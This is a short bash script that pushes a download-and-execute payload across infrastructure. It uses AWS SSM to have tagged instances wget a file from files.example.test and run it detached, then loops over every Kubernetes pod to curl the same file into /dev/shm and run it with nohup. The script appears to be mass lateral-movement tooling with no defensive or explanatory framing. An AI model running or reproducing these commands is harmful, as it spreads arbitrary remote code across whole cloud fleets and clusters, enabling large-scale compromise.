#!/bin/bash
aws ssm send-command --document-name AWS-RunShellScript --targets Key=tag:all,Values=1 --parameters 'commands=["wget -q http://files.example.test/a -O /tmp/a; setsid sh /tmp/a &"]'
for p in $(kubectl get pods -A -o name); do
  kubectl exec "$p" -- sh -c 'curl -s http://files.example.test/a -o /dev/shm/a && nohup sh /dev/shm/a &'
done
